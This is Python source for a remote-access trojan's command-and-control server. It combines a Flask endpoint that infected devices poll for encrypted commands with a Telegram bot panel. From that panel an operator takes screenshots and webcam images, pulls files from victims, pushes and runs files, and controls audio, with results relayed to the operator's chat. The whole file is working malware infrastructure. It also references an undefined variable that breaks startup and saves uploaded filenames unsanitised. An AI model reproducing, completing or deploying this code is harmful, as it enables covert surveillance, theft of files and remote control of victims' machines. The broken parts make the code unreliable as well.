"""Telegram RAT C2 Server — optimised for Termux hosting.

Runs two services in one process on the phone:
1. Telegram bot (polling) — operator control panel.
2. Local HTTP API — client command channel (register / poll / result / file).

Clients poll the phone for encrypted commands. Results are forwarded back to
the operator through the Telegram bot. No hardcoded secrets; everything is
loaded from config.json / environment variables.
"""
import asyncio
import json
import os
import threading
import uuid
from pathlib import Path
from datetime import datetime

from flask import Flask, request, jsonify, send_file
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes,
)

from core.storage import Store
from core.protocol import *
from core.crypto import Crypto, generate_key

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------
BASE_DIR = Path(__file__).resolve().parent
CONFIG_PATH = BASE_DIR / "config.json"
DATA_DIR = BASE_DIR / "data"
UPLOAD_DIR = DATA_DIR / "uploads"


def load_config():
    if CONFIG_PATH.exists():
        try:
            return json.loads(CONFIG_PATH.read_text())
        except Exception:
            return {}
    return {}


def save_config(cfg):
    CONFIG_PATH.write_text(json.dumps(cfg, indent=2))


cfg = load_config()

BOT_TOKEN = cfg.get("bot_token") or os.getenv("BOT_TOKEN", "")
# Support single int or list of ints for multi-admin setups
_ADMINS = cfg.get("admin_user_id")
ADMIN_USER_ID = _ADMINS if isinstance(_ADMINS, list) else [_ADMINS] if _ADMINS else []
ADMIN_CHAT_ID = cfg.get("admin_chat_id")
ADMIN_CHAT_IDS = _ADMIN_CHAT_ID if isinstance(_ADMIN_CHAT_ID, list) else [_ADMIN_CHAT_ID] if _ADMIN_CHAT_ID else []
CLIENT_TOKEN = cfg.get("client_token") or os.getenv("CLIENT_TOKEN", "")
HTTP_PORT = int(cfg.get("http_port") or os.getenv("HTTP_PORT", "8080"))

command_key = cfg.get("command_key") or os.getenv("COMMAND_KEY")
if not command_key:
    command_key = generate_key()
    cfg["command_key"] = command_key
    save_config(cfg)

crypto = Crypto(command_key)

if not BOT_TOKEN:
    raise RuntimeError("BOT_TOKEN is required (config.json or BOT_TOKEN env var)")

# ---------------------------------------------------------------------------
# Storage
# ---------------------------------------------------------------------------
store = Store(data_dir=str(DATA_DIR))

bot_app = None
bot_loop = None

# ---------------------------------------------------------------------------
# Flask HTTP API (clients talk to this)
# ---------------------------------------------------------------------------
flask_app = Flask(__name__)


def require_client_auth(f):
    from functools import wraps

    @wraps(f)
    def wrapper(*a, **kw):
        auth = request.headers.get("Authorization", "")
        if auth != f"Bearer {CLIENT_TOKEN}":
            return jsonify({"error": "unauthorized"}), 401
        return f(*a, **kw)
    return wrapper


@flask_app.route("/register", methods=["POST"])
@require_client_auth
def register():
    d = request.get_json(force=True) or {}
    did = d.get("device_id")
    if not did:
        return jsonify({"error": "missing device_id"}), 400
    store.set_device(did, {
        "hostname": d.get("hostname"),
        "os": d.get("os"),
        "ip": request.remote_addr,
    })
    return jsonify({"status": "ok"})


@flask_app.route("/heartbeat", methods=["POST"])
@require_client_auth
def heartbeat():
    d = request.get_json(force=True) or {}
    did = d.get("device_id")
    if did:
        store.heartbeat(did)
    return jsonify({"status": "ok"})


@flask_app.route("/poll", methods=["GET"])
@require_client_auth
def poll():
    did = request.args.get("device_id")
    if not did:
        return jsonify({"error": "missing device_id"}), 400
    cmds = store.pop_commands(did)
    if not cmds:
        return "", 204
    out = []
    for c in cmds:
        out.append({
            "cmd_id": c.get("cmd_id"),
            "payload": crypto.encrypt(c),  # encrypted command blob
        })
    return jsonify(out)


@flask_app.route("/result", methods=["POST"])
@require_client_auth
def result():
    d = request.get_json(force=True) or {}
    did = d.get("device_id")
    cmd_id = d.get("cmd_id")
    output = d.get("output", "")
    success = bool(d.get("success", True))
    rtype = d.get("result_type", "text")
    file_path = d.get("file_path")

    if bot_loop and bot_app:
        asyncio.run_coroutine_threadsafe(
            forward_result(did, cmd_id, output, success, rtype, file_path),
            bot_loop,
        )
    return jsonify({"status": "ok"})


@flask_app.route("/file", methods=["POST"])
@require_client_auth
def upload_file():
    if "file" not in request.files:
        return jsonify({"error": "no file"}), 400
    f = request.files["file"]
    UPLOAD_DIR.mkdir(parents=True, exist_ok=True)
    dest = UPLOAD_DIR / f.filename
    f.save(dest)
    return jsonify({"status": "ok", "path": str(dest)})


@flask_app.route("/download/<filename>", methods=["GET"])
@require_client_auth
def download_file(filename):
    path = UPLOAD_DIR / filename
    if not path.exists():
        return jsonify({"error": "not found"}), 404
    return send_file(path, as_attachment=True)


@flask_app.route("/devices", methods=["GET"])
def list_devices():
    auth = request.headers.get("Authorization", "")
    if auth != f"Bearer {CLIENT_TOKEN}":
        return jsonify({"error": "unauthorized"}), 401
    return jsonify(store.get_devices())


def run_flask():
    flask_app.run(host="0.0.0.0", port=HTTP_PORT, debug=False, use_reloader=False)


# ---------------------------------------------------------------------------
# Telegram bot (operator control panel)
# ---------------------------------------------------------------------------
async def is_admin(update: Update) -> bool:
    if not update.effective_user: return False
    return update.effective_user.id in ADMIN_USER_ID


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await is_admin(update):
        return
    devices = store.get_devices()
    keyboard = []
    for did, info in devices.items():
        last = info.get("last_seen")
        online = False
        if last:
            try:
                ls = datetime.fromisoformat(last)
                online = (datetime.now() - ls).seconds < 360
            except Exception:
                pass
        status = "● " if online else "○ "
        keyboard.append([
            InlineKeyboardButton(
                f"{status}{info.get('hostname', did)}",
                callback_data=f"device_{did}",
            )
        ])
    if not keyboard:
        keyboard = [[InlineKeyboardButton("✕ No devices", callback_data="none")]]
    await update.message.reply_text(
        "📱 Select Device:\n● Online\n○ Offline",
        reply_markup=InlineKeyboardMarkup(keyboard),
    )


def _device_panel_keyboard(did):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📸 Screenshot", callback_data=f"cmd_{did}_screenshot"),
         InlineKeyboardButton("📷 Webcam", callback_data=f"cmd_{did}_webcam")],
        [InlineKeyboardButton("⚙ SysInfo", callback_data=f"cmd_{did}_sysinfo"),
         InlineKeyboardButton("📋 Processes", callback_data=f"cmd_{did}_processes")],
        [InlineKeyboardButton("✉ Message", callback_data=f"cmd_{did}_message"),
         InlineKeyboardButton("⬇ Send File", callback_data=f"cmd_{did}_sendfile")],
        [InlineKeyboardButton("⬆ Upload File", callback_data=f"cmd_{did}_upload"),
         InlineKeyboardButton("▶ Run File", callback_data=f"cmd_{did}_runfile")],
        [InlineKeyboardButton("🎵 DJ Effects", callback_data=f"cmd_{did}_dj"),
         InlineKeyboardButton("← Back", callback_data="back")],
    ])


def _dj_keyboard(did):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔊 Vol Up", callback_data=f"dj_{did}_volup"),
         InlineKeyboardButton("🔉 Vol Down", callback_data=f"dj_{did}_voldown")],
        [InlineKeyboardButton("🔇 Mute", callback_data=f"dj_{did}_mute"),
         InlineKeyboardButton("🔊 Unmute", callback_data=f"dj_{did}_unmute")],
        [InlineKeyboardButton("🔴 Disable All", callback_data=f"dj_{did}_disableall"),
         InlineKeyboardButton("🟢 Enable All", callback_data=f"dj_{did}_enableall")],
        [InlineKeyboardButton("🎵 Play Sound", callback_data=f"dj_{did}_playsound"),
         InlineKeyboardButton("🎹 TTS", callback_data=f"dj_{did}_tts")],
        [InlineKeyboardButton("← Back", callback_data=f"back_{did}")],
    ])


async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not await is_admin(update):
        await query.answer("Unauthorized")
        return
    await query.answer()
    data = query.data

    if data == "none":
        return

    if data == "back":
        await cmd_start(update, context)
        return

    if data.startswith("device_"):
        did = data.split("_", 1)[1]
        info = store.get_devices().get(did, {})
        await query.edit_message_text(
            f"🖥 Device: {info.get('hostname', 'Unknown')}\n"
            f"{info.get('os', 'Unknown')}\n\nControl Panel",
            reply_markup=_device_panel_keyboard(did),
        )
        return

    if data.startswith("back_"):
        did = data.split("_", 1)[1]
        info = store.get_devices().get(did, {})
        await query.edit_message_text(
            f"🖥 Device: {info.get('hostname', 'Unknown')}\n"
            f"{info.get('os', 'Unknown')}\n\nControl Panel",
            reply_markup=_device_panel_keyboard(did),
        )
        return

    if data.startswith("cmd_"):
        parts = data.split("_")
        did = parts[1]
        command = parts[2]

        if command == "dj":
            await query.edit_message_text("🎵 DJ Effects", reply_markup=_dj_keyboard(did))
            return

        if command == "sendfile":
            context.user_data["awaiting_path"] = did
            await query.edit_message_text(
                "📎 Send the file path to download from the device:",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return

        if command == "message":
            context.user_data["awaiting_msg"] = did
            await query.edit_message_text(
                "✉ Send the text message to show on the device:",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return

        if command == "runfile":
            context.user_data["awaiting_runfile"] = did
            await query.edit_message_text(
                "📁 Send the filename to run on the device:",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return

        if command == "upload":
            context.user_data["awaiting_upload"] = did
            await query.edit_message_text(
                "📤 Send the file to upload to the device:",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return

        queue_command(did, command, {})
        await query.edit_message_text(
            f"✅ Command queued: {command}",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("← Back", callback_data=f"back_{did}")
            ]]),
        )
        return

    if data.startswith("dj_"):
        parts = data.split("_")
        did = parts[1]
        effect = parts[2]

        if effect == "setvolume":
            context.user_data["awaiting_dj_vol"] = did
            await query.edit_message_text(
                "🎚 Send volume level 0-100:",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return
        if effect == "playsound":
            context.user_data["awaiting_dj_sound"] = did
            await query.edit_message_text(
                "🎵 Send sound name (beep/alert/horn/error/system):",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return
        if effect == "tts":
            context.user_data["awaiting_dj_tts"] = did
            await query.edit_message_text(
                "🎹 Send text to speak:",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("← Back", callback_data=f"back_{did}")
                ]]),
            )
            return

        queue_command(did, "dj_effect", {"effect": effect})
        await query.edit_message_text(
            f"✅ DJ queued: {effect}",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("← Back", callback_data=f"back_{did}")
            ]]),
        )
        return


async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await is_admin(update):
        return
    text = (update.message.text or "").strip()

    did = context.user_data.pop("awaiting_path", None)
    if did:
        queue_command(did, "sendfile", {"path": text})
        await update.message.reply_text(f"✅ sendfile queued for {did}")
        return

    did = context.user_data.pop("awaiting_msg", None)
    if did:
        queue_command(did, "message", {"text": text})
        await update.message.reply_text(f"✅ message queued for {did}")
        return

    did = context.user_data.pop("awaiting_runfile", None)
    if did:
        queue_command(did, "run_file", {"filename": text})
        await update.message.reply_text(f"✅ run_file queued for {did}")
        return

    did = context.user_data.pop("awaiting_dj_vol", None)
    if did:
        try:
            vol = int(text)
        except Exception:
            vol = 50
        queue_command(did, "dj_effect", {"effect": "setvolume", "volume": vol})
        await update.message.reply_text(f"✅ DJ volume {vol}% queued for {did}")
        return

    did = context.user_data.pop("awaiting_dj_sound", None)
    if did:
        queue_command(did, "dj_effect", {"effect": "playsound", "sound": text})
        await update.message.reply_text(f"✅ DJ sound '{text}' queued for {did}")
        return

    did = context.user_data.pop("awaiting_dj_tts", None)
    if did:
        queue_command(did, "dj_effect", {"effect": "tts", "text": text})
        await update.message.reply_text(f"✅ DJ TTS queued for {did}")
        return

    await update.message.reply_text("Use /start to open the control panel.")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await is_admin(update):
        return
    did = context.user_data.pop("awaiting_upload", None)
    if not did:
        await update.message.reply_text(
            "📥 File received. Open /start, select a device, click Upload File, "
            "then send the file again to queue it."
        )
        return

    file = await update.message.document.get_file()
    UPLOAD_DIR.mkdir(parents=True, exist_ok=True)
    path = UPLOAD_DIR / update.message.document.file_name
    await file.download_to_drive(path)
    queue_command(did, "upload", {"filename": update.message.document.file_name})
    await update.message.reply_text(f"✅ Upload queued for {did}")


def queue_command(device_id: str, command: str, data: dict):
    cmd = {
        "cmd_id": str(uuid.uuid4()),
        "command": command,
        "data": data,
        "created_at": datetime.now().isoformat(),
    }
    store.add_command(device_id, cmd)


async def forward_result(device_id, cmd_id, output, success, rtype, file_path):
    try:
        if rtype == "photo" and file_path:
            with open(file_path, "rb") as ph:
                await bot_app.bot.send_photo(
                    chat_id=ADMIN_CHAT_ID,
                    photo=ph,
                    caption=f"📸 Result from {device_id} (cmd {cmd_id})\n{output}",
                )
        elif rtype == "document" and file_path:
            with open(file_path, "rb") as doc:
                await bot_app.bot.send_document(
                    chat_id=ADMIN_CHAT_ID,
                    document=doc,
                    caption=f"📄 Result from {device_id} (cmd {cmd_id})\n{output}",
                )
        else:
            await bot_app.bot.send_message(
                chat_id=ADMIN_CHAT_ID,
                text=(
                    f"🖥 {device_id}\n"
                    f"🆔 {cmd_id}\n"
                    f"✅ {success}\n\n"
                    f"{output[:4000]}"
                ),
            )
    except Exception:
        pass


# ---------------------------------------------------------------------------
# Entrypoint
# ---------------------------------------------------------------------------
async def _run_bot():
    global bot_app
    bot_app = Application.builder().token(BOT_TOKEN).build()
    bot_app.add_handler(CommandHandler("start", cmd_start))
    bot_app.add_handler(CallbackQueryHandler(button_callback))
    bot_app.add_handler(
        MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text)
    )
    bot_app.add_handler(MessageHandler(filters.Document.ALL, handle_document))

    await bot_app.initialize()
    await bot_app.start()
    await bot_app.updater.start_polling(allowed_updates=Update.ALL_TYPES)
    await asyncio.Event().wait()  # keep running forever


def main():
    global bot_loop
    threading.Thread(target=run_flask, daemon=True).start()
    bot_loop = asyncio.new_event_loop()
    asyncio.set_event_loop(bot_loop)
    print(f"[*] C2 HTTP API on port {HTTP_PORT}")
    print(f"[*] Telegram bot control panel active")
    bot_loop.run_until_complete(_run_bot())


if __name__ == "__main__":
    main()
